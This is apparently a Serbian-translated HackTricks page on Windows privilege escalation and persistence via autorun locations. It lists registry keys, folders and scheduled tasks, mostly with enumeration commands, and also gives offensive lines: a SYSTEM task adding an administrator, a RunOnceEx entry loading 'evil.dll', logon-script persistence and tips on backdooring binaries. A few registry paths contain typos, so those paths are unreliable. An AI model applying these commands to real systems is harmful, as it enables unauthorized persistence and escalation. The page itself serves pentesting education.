# <span class="translation-source-anchor" id="privilege-escalation-with-autoruns"></span>Podizanje privilegija pomoću programa Autoruns

{{#include ../../banners/hacktricks-training.md}}



## WMIC

**Wmic** se može koristiti za pokretanje programa pri **pokretanju sistema**. Pomoću sledeće komande proverite koji su binarni fajlovi podešeni da se pokreću pri pokretanju sistema:

```bash
wmic startup get caption,command 2>nul & ^
Get-CimInstance Win32_StartupCommand | select Name, command, Location, User | fl
```

## <span class="translation-source-anchor" id="scheduled-tasks"></span>Planirani zadaci

**Zadaci** se mogu zakazati da se pokreću sa **određenom učestalošću**. Pomoću sledećih komandi proverite koji su binarni fajlovi zakazani za pokretanje:

```bash
schtasks /query /fo TABLE /nh | findstr /v /i "disable deshab"
schtasks /query /fo LIST 2>nul | findstr TaskName
schtasks /query /fo LIST /v > schtasks.txt; cat schtasks.txt | grep "SYSTEM\|Task To Run" | grep -B 1 SYSTEM
Get-ScheduledTask | where {$_.TaskPath -notlike "\Microsoft*"} | ft TaskName,TaskPath,State

#Requires an elevated caller to register a task as SYSTEM
#You can also write that content on a bat file that is being executed by a scheduled task
schtasks /Create /RU "SYSTEM" /SC ONLOGON /TN "SchedPE" /TR "cmd /c net localgroup administrators user /add"
```

Zadatak kreiran pomoću `/sc ONLOGON /rl HIGHEST` zahteva najviši nivo pokretanja **dostupan registrovanom principalu**; sam ovaj prekidač ne menja taj principal niti zaobilazi UAC. Proces sa niskim privilegijama ne može da registruje zadatak sa najvišim nivoom pokretanja niti da izabere SYSTEM kao identitet zadatka. Gornji primer posmatrajte kao radnju za već podignut proces, a ne kao put od običnog korisnika do SYSTEM naloga.<sup>[[8]](#references)</sup>

Omogućen zadatak koji se izvršava kao SYSTEM treba proveriti čak i kada su njegova definicija i datoteka radnje zaštićene. [Da bi se zadatak pokrenuo na zahtev, Planeru zadataka je potrebna dozvola za njegovo izvršavanje](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks). Ako korisnik sa niskim privilegijama ima tu dozvolu, proverite tačnu radnju, naročito PowerShell skripte koje menjaju ACL-ove usluge Active Directory ili resetuju podešavanja zaštite naloga. Proverite postavku zadatka `AllowDemandStart` i potvrdite ulaze i efekte skripte; dozvola za pokretanje fiksnog zadatka sama po sebi ne podrazumeva proizvoljno izvršavanje koda.

## <span class="translation-source-anchor" id="folders"></span>Fascikle

Svi binarni fajlovi u **fasciklama Startup pokreću se pri pokretanju sistema**. Uobičajene fascikle Startup navedene su u nastavku, ali fascikla Startup je određena u registru. [Ovde pročitajte gde.](privilege-escalation-with-autorun-binaries.md#startup-path)

```bash
dir /b "C:\Documents and Settings\All Users\Start Menu\Programs\Startup" 2>nul
dir /b "C:\Documents and Settings\%username%\Start Menu\Programs\Startup" 2>nul
dir /b "%programdata%\Microsoft\Windows\Start Menu\Programs\Startup" 2>nul
dir /b "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup" 2>nul
Get-ChildItem "C:\Users\All Users\Start Menu\Programs\Startup"
Get-ChildItem "C:\Users\$env:USERNAME\Start Menu\Programs\Startup"
```

Stavka Startup korisnika sa višim privilegijama može pokrenuti zaštićenu skriptu koja iznova otvara datoteke iz direktorijuma u koji drugi korisnik može da upisuje. Pre nego što taj direktorijum smatrate putem za podizanje privilegija, proverite **stvarni identitet za prijavljivanje** stavke, ulazni direktorijum skripte i njegove ACL-ove, kao i tačnu radnju. Posebno, [`hh.exe` otvara kompajlirane datoteke HTML Help-a (`.chm`)](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/htmlhelp/about-the-html-help-executable-program); skripta koja mu prosleđuje datoteke koje je dostavio pozivalac prelazi granicu poverenja u sadržaj, čak i ako proverava naziv datoteke ili njene prve bajtove. [Smernice za HTML Help mogu da ograniče izvršne prečice](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/htmlhelp/system-policies-for-shortcut-and-winhelp-commands), zato proverite instaliranu smernicu i ponašanje sadržaja kojem se može pristupiti. Sama ekstenzija `.chm` ili magični bajtovi ne dokazuju da će se izvršiti kod sa višim privilegijama. Proverite autorun, komandnu liniju procesa i dozvole nad putanjom, bez otvaranja nepouzdane datoteke tokom popisivanja.

Ista granica poverenja u sadržaj postoji kada osoba sa višim privilegijama **ručno otvori** datoteku `.chm` iz fascikle sa dokumentacijom koju drugi korisnik može da zameni. Proverite tačnu datoteku i dozvole za upis u nadređeni direktorijum, stvarni identitet preglednika i događaj otvaranja, kao i efektivnu smernicu za HTML Help. Fascikla u koju može da se upisuje ili zahtev za pregled dokumentacije ne dokazuju da je korisnik sa višim privilegijama otvorio sadržaj pod kontrolom napadača.

> **Напомена**: Рањивости за *прелазак путање* при распакивању архива (као што је она злоупотребљена у WinRAR-у пре верзије 7.13 – CVE-2025-8088) могу се искористити за **смештање корисних садржаја директно у ове фасцикле за покретање током распакивања**, што доводи до извршавања кода при следећем пријављивању корисника. Детаљан приказ ове технике погледајте у:


{{#ref}}
../../generic-hacking/archive-extraction-path-traversal.md
{{#endref}}



## <span class="translation-source-anchor" id="registry"></span>Регистар

> [!TIP]
> [Напомена од овог места](https://answers.microsoft.com/en-us/windows/forum/all/delete-registry-key/d425ae37-9dcc-4867-b49c-723dcd15147f): Регистарски унос **Wow6432Node** указује на то да користите 64-битну верзију оперативног система Windows. Оперативни систем користи овај кључ за приказ засебног погледа на HKEY_LOCAL_MACHINE\SOFTWARE за 32-битне апликације које се извршавају на 64-битним верзијама оперативног система Windows.

### <span class="translation-source-anchor" id="runs"></span>Покреће

**Уобичајено познати** кључеви регистра за аутоматско покретање:

- `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`
- `HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run`
- `HKCU\Software\Wow6432Npde\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run`
- `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Runonce`
- `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunonceEx`

Регистарски кључеви познати као **Run** и **RunOnce** намењени су аутоматском покретању програма при сваком пријављивању корисника на систем. Командна линија додељена као вредност података кључа ограничена је на највише 260 знакова.<sup>[[2]](#references)</sup>

**Покретање услуга** (може да контролише аутоматско покретање услуга приликом покретања система):

- `HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce`
- `HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices`
- `HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices`

**RunOnceEx:**

- `HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnceEx`
- `HKEY_LOCAL_MACHINE\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnceEx`

У оперативном систему Windows Vista и новијим верзијама, регистарски кључеви **Run** и **RunOnce** не генеришу се аутоматски. Уноси у овим кључевима могу директно да покрећу програме или да их наведу као зависности. На пример, да би се DLL датотека учитала при пријављивању, може се користити регистарски кључ **RunOnceEx** заједно са кључем „Depend“. Ово се демонстрира додавањем регистарског уноса за извршавање „C:\temp\evil.dll“ при покретању система:<sup>[[2]](#references)</sup>

```
reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnceEx\\0001\\Depend /v 1 /d "C:\\temp\\evil.dll"
```

> [!TIP]
> **Експлоатација 1**: Ако можете да пишете у било који од наведених регистарских кључева у оквиру **HKLM** , можете да повећате привилегије када се пријави други корисник.

> [!TIP]
> **Експлоатација 2**: Ако можете да замените било коју од бинарних датотека наведених у било ком од регистарских кључева у оквиру **HKLM** , можете да измените ту бинарну датотеку и додате јој позадинска врата која ће се покренути када се пријави други корисник, чиме се повећавају привилегије.

```bash
#CMD
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunE

reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices
reg query HKCU\Software\Wow5432Node\Microsoft\Windows\CurrentVersion\RunServices

reg query HKLM\Software\Microsoft\Windows\RunOnceEx
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\RunOnceEx
reg query HKCU\Software\Microsoft\Windows\RunOnceEx
reg query HKCU\Software\Wow6432Node\Microsoft\Windows\RunOnceEx

#PowerShell
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunE'

Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServicesOnce'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunServices'

Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\RunOnceEx'
Get-ItemProperty -Path 'Registry::HKLM\Software\Wow6432Node\Microsoft\Windows\RunOnceEx'
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\RunOnceEx'
Get-ItemProperty -Path 'Registry::HKCU\Software\Wow6432Node\Microsoft\Windows\RunOnceEx'
```

### <span class="translation-source-anchor" id="startup-path"></span>Путања за покретање

- `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders`
- `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders`
- `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders`

Пречице смештене у фасциклу **Startup** аутоматски покрећу услуге или апликације приликом пријављивања корисника или поновног покретања система. Локација фасцикле **Startup** дефинисана је у регистру и за опсег **локалне машине** и за опсег **тренутног корисника** . То значи да свака пречица додата на ове наведене локације **Startup** осигурава покретање повезане услуге или програма након пријављивања или поновног покретања, што је једноставан начин за заказивање аутоматског покретања програма.<sup>[[1]](#references)[[2]](#references)</sup>

> [!TIP]
> Ако можете да замените било коју ставку \[User] Shell Folder у оквиру **HKLM**, моћи ћете да је усмерите на фасциклу под својом контролом и поставите позадинска врата која ће се извршавати сваки пут када се корисник пријави на систем, чиме се повећавају привилегије.

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v "Common Startup"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders" /v "Common Startup"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders" /v "Common Startup"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v "Common Startup"

Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders' -Name "Common Startup"
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders' -Name "Common Startup"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders' -Name "Common Startup"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders' -Name "Common Startup"
```

### UserInitMprLogonScript

- `HKCU\Environment\UserInitMprLogonScript`

Ова вредност регистра по кориснику може да упућује на скрипту или команду која се извршава када се тај корисник пријави. То је првенствено примитив за **постојаност** , јер се покреће само у контексту погођеног корисника, али ипак вреди проверити га током прегледа активности након експлоатације и механизама за аутоматско покретање.<sup>[[3]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Ако можете да упишете ову вредност за тренутног корисника, можете поново покренути извршавање при следећој интерактивној пријави, без администраторских права. Ако можете да је упишете у кошницу регистра другог корисника, можда ћете добити могућност извршавања кода када се тај корисник пријави.

```bash
reg query "HKCU\Environment" /v "UserInitMprLogonScript"
reg add "HKCU\Environment" /v "UserInitMprLogonScript" /t REG_SZ /d "C:\Users\Public\logon.bat" /f
reg delete "HKCU\Environment" /v "UserInitMprLogonScript" /f

Get-ItemProperty -Path 'Registry::HKCU\Environment' -Name "UserInitMprLogonScript"
Set-ItemProperty -Path 'Registry::HKCU\Environment' -Name "UserInitMprLogonScript" -Value 'C:\Users\Public\logon.bat'
Remove-ItemProperty -Path 'Registry::HKCU\Environment' -Name "UserInitMprLogonScript"
```

Notes:

- Предност дајте пуним путањама до датотека `.bat`, `.cmd`, `.ps1` или других датотека покретача које циљни корисник већ може да чита.
- Ово остаје активно и после одјаве или поновног покретања, све док се вредност не уклони.
- За разлику од `HKLM\...\Run`, ово само по себи **не** даје повишене привилегије; реч је о механизму постојаности у опсегу корисника.

### <span class="translation-source-anchor" id="winlogon-keys"></span>Кључеви Winlogon-а

`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`

Кључ **Userinit** је обично подешен на **userinit.exe**. Међутим, ако се овај кључ измени, извршну датотеку наведену у њему такође ће покренути **Winlogon** приликом пријављивања корисника. Слично томе, кључ **Shell** треба да упућује на **explorer.exe**, подразумевану љуску оперативног система Windows.<sup>[[1]](#references)</sup>

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Userinit"
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Shell"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name "Userinit"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name "Shell"
```

> [!TIP]
> Ако можете да препишете вредност у регистру или бинарну датотеку, моћи ћете да повисите привилегије.

### <span class="translation-source-anchor" id="policy-settings"></span>Поставке смерница

- `HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer`
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer`

Проверите кључ **Run** .

```bash
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v "Run"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer" /v "Run"
Get-ItemProperty -Path 'Registry::HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' -Name "Run"
Get-ItemProperty -Path 'Registry::HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' -Name "Run"
```

### <span class="translation-source-anchor" id="alternateshell"></span>Alternativna ljuska

### <span class="translation-source-anchor" id="changing-the-safe-mode-command-prompt"></span>Промена командне линије у безбедном режиму

У регистру оперативног система Windows, под `HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot`, налази се вредност **`AlternateShell`** , која је подразумевано постављена на `cmd.exe`. То значи да се при избору опције „Безбедни режим са командном линијом“ током покретања (притиском на F8) користи `cmd.exe`. Међутим, рачунар је могуће подесити тако да се аутоматски покреће у овом режиму, без потребе да притиснете F8 и ручно га изаберете.

Кораци за додавање опције покретања која аутоматски покреће систем у „Безбедном режиму са командном линијом“:<sup>[[5]](#references)</sup>

1. Промените атрибуте датотеке `boot.ini` да бисте уклонили ознаке за само читање, системску и скривену датотеку: `attrib c:\boot.ini -r -s -h`
2. Отворите `boot.ini` ради уређивања.
3. Унесите ред попут овог: `multi(0)disk(0)rdisk(0)partition(1)\WINDOWS="Microsoft Windows XP Professional" /fastdetect /SAFEBOOT:MINIMAL(ALTERNATESHELL)`
4. Сачувајте измене у датотеци `boot.ini`.
5. Вратите првобитне атрибуте датотеке: `attrib c:\boot.ini +r +s +h`

- **Експлоатација 1:** Измена кључа регистра **AlternateShell** омогућава подешавање прилагођене командне љуске, што се потенцијално може искористити за неовлашћени приступ.
- **Eksploatacija 2 (dozvole za upis u PATH):** Dozvole za upis u bilo koji deo sistemske promenljive **PATH** , naročito pre `C:\Windows\system32`, omogućavaju izvršavanje prilagođenog `cmd.exe`, koji može poslužiti kao backdoor ako se sistem pokrene u bezbednom režimu.
- **Eksploatacija 3 (dozvole za upis u PATH i boot.ini):** Dozvola za upis u `boot.ini` omogućava automatsko pokretanje u bezbednom režimu, čime se olakšava neovlašćeni pristup pri sledećem ponovnom pokretanju.

Da biste proverili trenutnu postavku **AlternateShell** , upotrebite sledeće komande:

```bash
reg query HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot /v AlternateShell
Get-ItemProperty -Path 'Registry::HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot' -Name 'AlternateShell'
```

### <span class="translation-source-anchor" id="installed-component"></span>Instalirana komponenta

Active Setup je funkcija sistema Windows koja se **pokreće pre nego što se okruženje radne površine u potpunosti učita**. Ona daje prioritet izvršavanju određenih komandi, koje moraju da se dovrše pre nego što se nastavi prijavljivanje korisnika. Ovaj proces se odvija čak i pre pokretanja drugih stavki pri pokretanju, kao što su one u odeljcima Run ili RunOnce registra.

Active Setup se upravlja putem sledećih ključeva registra:

- `HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components`
- `HKLM\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components`
- `HKCU\SOFTWARE\Microsoft\Active Setup\Installed Components`
- `HKCU\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components`

Unutar ovih ključeva nalaze se različiti potključevi, od kojih svaki odgovara određenoj komponenti. Posebno su značajne sledeće vrednosti ključeva:

- **Instalirano:**
  - `0` označava da se komanda komponente neće izvršiti.
  - `1` znači da će se komanda izvršiti jednom za svakog korisnika; to je podrazumevano ponašanje ako nedostaje vrednost `IsInstalled`.
- **StubPath:** Definiše komandu koju izvršava Active Setup. To može biti bilo koja ispravna komandna linija, na primer pokretanje programa `notepad`.

**Bezbednosni uvidi:**

- Izmena ključa ili upisivanje u njega, kada je **`IsInstalled`** postavljen na `"1"` i sadrži određeni **`StubPath`** , može dovesti do neovlašćenog izvršavanja komandi, potencijalno radi eskalacije privilegija.
- Izmena binarne datoteke na koju upućuje bilo koja vrednost **`StubPath`** takođe može omogućiti eskalaciju privilegija, ukoliko postoje dovoljne dozvole.

Za pregled konfiguracija **`StubPath`** u Active Setup komponentama mogu se upotrebiti sledeće komande:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components" /s /v StubPath
reg query "HKCU\SOFTWARE\Microsoft\Active Setup\Installed Components" /s /v StubPath
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components" /s /v StubPath
reg query "HKCU\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components" /s /v StubPath
```

### <span class="translation-source-anchor" id="browser-helper-objects"></span>Pomoćni objekti pregledača

### <span class="translation-source-anchor" id="overview-of-browser-helper-objects-bhos"></span>Pregled pomoćnih objekata pregledača (BHO)

Pomoćni objekti pregledača (BHO) jesu DLL moduli koji dodaju dodatne funkcije Microsoft Internet Exploreru. Učitavaju se u Internet Explorer i Windows Explorer pri svakom pokretanju. Međutim, njihovo izvršavanje može se blokirati postavljanjem ključa **NoExplorer** na 1, čime se sprečava njihovo učitavanje u instance Windows Explorera.<sup>[[1]](#references)</sup>

BHO objekti su kompatibilni sa sistemom Windows 10 preko Internet Explorera 11, ali nisu podržani u Microsoft Edgeu, podrazumevanom pregledaču u novijim verzijama sistema Windows.

Da biste pregledali BHO objekte registrovane na sistemu, možete proveriti sledeće ključeve registra:

- `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects`
- `HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects`

Сваки BHO је представљен својим **CLSID** идентификатором у регистру, који служи као јединствени идентификатор. Детаљне информације о сваком CLSID-у можете пронаћи у `HKLM\SOFTWARE\Classes\CLSID\{<CLSID>}`.

За претраживање BHO-а у регистру можете користити следеће команде:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects" /s
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects" /s
```

### <span class="translation-source-anchor" id="internet-explorer-extensions"></span>Додаци за Internet Explorer

- `HKLM\Software\Microsoft\Internet Explorer\Extensions`
- `HKLM\Software\Wow6432Node\Microsoft\Internet Explorer\Extensions`

Имајте на уму да ће регистар садржати по један нови унос за сваки DLL, представљен ознаком **CLSID**. Информације о CLSID-у можете пронаћи у `HKLM\SOFTWARE\Classes\CLSID\{<CLSID>}`

### <span class="translation-source-anchor" id="font-drivers"></span>Драјвери за фонтове

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers`
- `HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers`

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers"
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers"
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers'
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers'
```

### <span class="translation-source-anchor" id="open-command"></span>Отвори команду

- `HKLM\SOFTWARE\Classes\htmlfile\shell\open\command`
- `HKLM\SOFTWARE\Wow6432Node\Classes\htmlfile\shell\open\command`

```bash
reg query "HKLM\SOFTWARE\Classes\htmlfile\shell\open\command" /v ""
reg query "HKLM\SOFTWARE\Wow6432Node\Classes\htmlfile\shell\open\command" /v ""
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Classes\htmlfile\shell\open\command' -Name ""
Get-ItemProperty -Path 'Registry::HKLM\SOFTWARE\Wow6432Node\Classes\htmlfile\shell\open\command' -Name ""
```

### <span class="translation-source-anchor" id="context-menu-com-handlers"></span>COM руковаоци контекстног менија

Руковаоци контекстног менија у Explorer-у су проширења љуске регистрована под кључевима као што су `HKLM\SOFTWARE\Classes\Directory\shellex\ContextMenuHandlers` и `HKLM\SOFTWARE\Classes\Folder\shellex\ContextMenuHandlers`. Подразумевана вредност руковаоца, а понекад и име његовог кључа, јесте CLSID. Пратите тај CLSID до `HKLM\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32`; подразумевана вредност тог кључа наводи DLL који се учитава када се руковалац позове.

```powershell
reg query "HKLM\SOFTWARE\Classes\Directory\shellex\ContextMenuHandlers" /s
reg query "HKLM\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32" /ve
Get-Acl 'Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\{CLSID}\InprocServer32' |
  Select-Object -ExpandProperty Access
```

Проверите и 32-битни и 64-битни приказ регистра. `HKCR` обједињује регистрације класа за корисника и за цео рачунар, па проверите који основни кључ ће процес разрешити. Идентитет са ниским привилегијама који може да мења вредност `InprocServer32` за цео рачунар може да преусмери процес са вишим привилегијама на други DLL, али је за ескалацију неопходно да тај процес позове руковаоца. Путања до DLL-а у коју може да се уписује може представљати сличан ризик чак и када је сама вредност у регистру заштићена.

### <span class="translation-source-anchor" id="image-file-execution-options"></span>Опције извршавања датотека слика

```
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options
HKLM\Software\Microsoft\Wow6432Node\Windows NT\CurrentVersion\Image File Execution Options
```

## SysInternals

Имајте на уму да **winpeas.exe већ претражује**[ **све локације**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS/winPEASexe) на којима можете пронаћи ставке за аутоматско покретање. Међутим, ако желите **свеобухватнији списак датотека које се аутоматски покрећу** , можете користити [autoruns ](https://docs.microsoft.com/en-us/sysinternals/downloads/autoruns)из пакета Sysinternals:

```
autorunsc.exe -m -nobanner -a * -ct /accepteula
```

## <span class="translation-source-anchor" id="more"></span>Još

**Пронађите још ставки за аутоматско покретање, попут оних у регистру, на** [**https://www.microsoftpressstore.com/articles/article.aspx?p=2762082\&seqNum=2**](https://www.microsoftpressstore.com/articles/article.aspx?p=2762082&seqNum=2)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Уобичајени механизми постојаности злонамерног софтвера](https://resources.infosecinstitute.com/common-malware-persistence-mechanisms/#gref)
- [2] [MITRE ATT&CK T1547.001 – Извршавање при покретању система или пријављивању: кључеви Run у регистру / фасцикла Startup](https://attack.mitre.org/techniques/T1547/001/)
- [3] [MITRE ATT&CK T1037.001 – Скрипте за иницијализацију при покретању система или пријављивању: скрипта за пријављивање (Windows)](https://attack.mitre.org/techniques/T1037/001/)
- [4] [Autoruns – категорије аутоматског покретања (Решавање проблема помоћу алата Windows Sysinternals, 2. издање)](https://www.microsoftpressstore.com/articles/article.aspx?p=2762082&seqNum=2)
- [5] [Како да додам опцију покретања која покреће алтернативну љуску?](https://www.itprotoday.com/cloud-computing/how-can-i-add-boot-option-starts-alternate-shell)
- [6] [Metasploit – pregled 04/03/2026](https://www.rapid7.com/blog/post/pt-metasploit-wrap-up-04-03-2026)
- [7] [Metasploit zahtev za spajanje #21032 – windows/persistence/userinit_mpr_logon_script](https://github.com/rapid7/metasploit-framework/pull/21032)
- [8] [Microsoft Learn – bezbednosni konteksti za zadatke](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks)

{{#include ../../banners/hacktricks-training.md}}
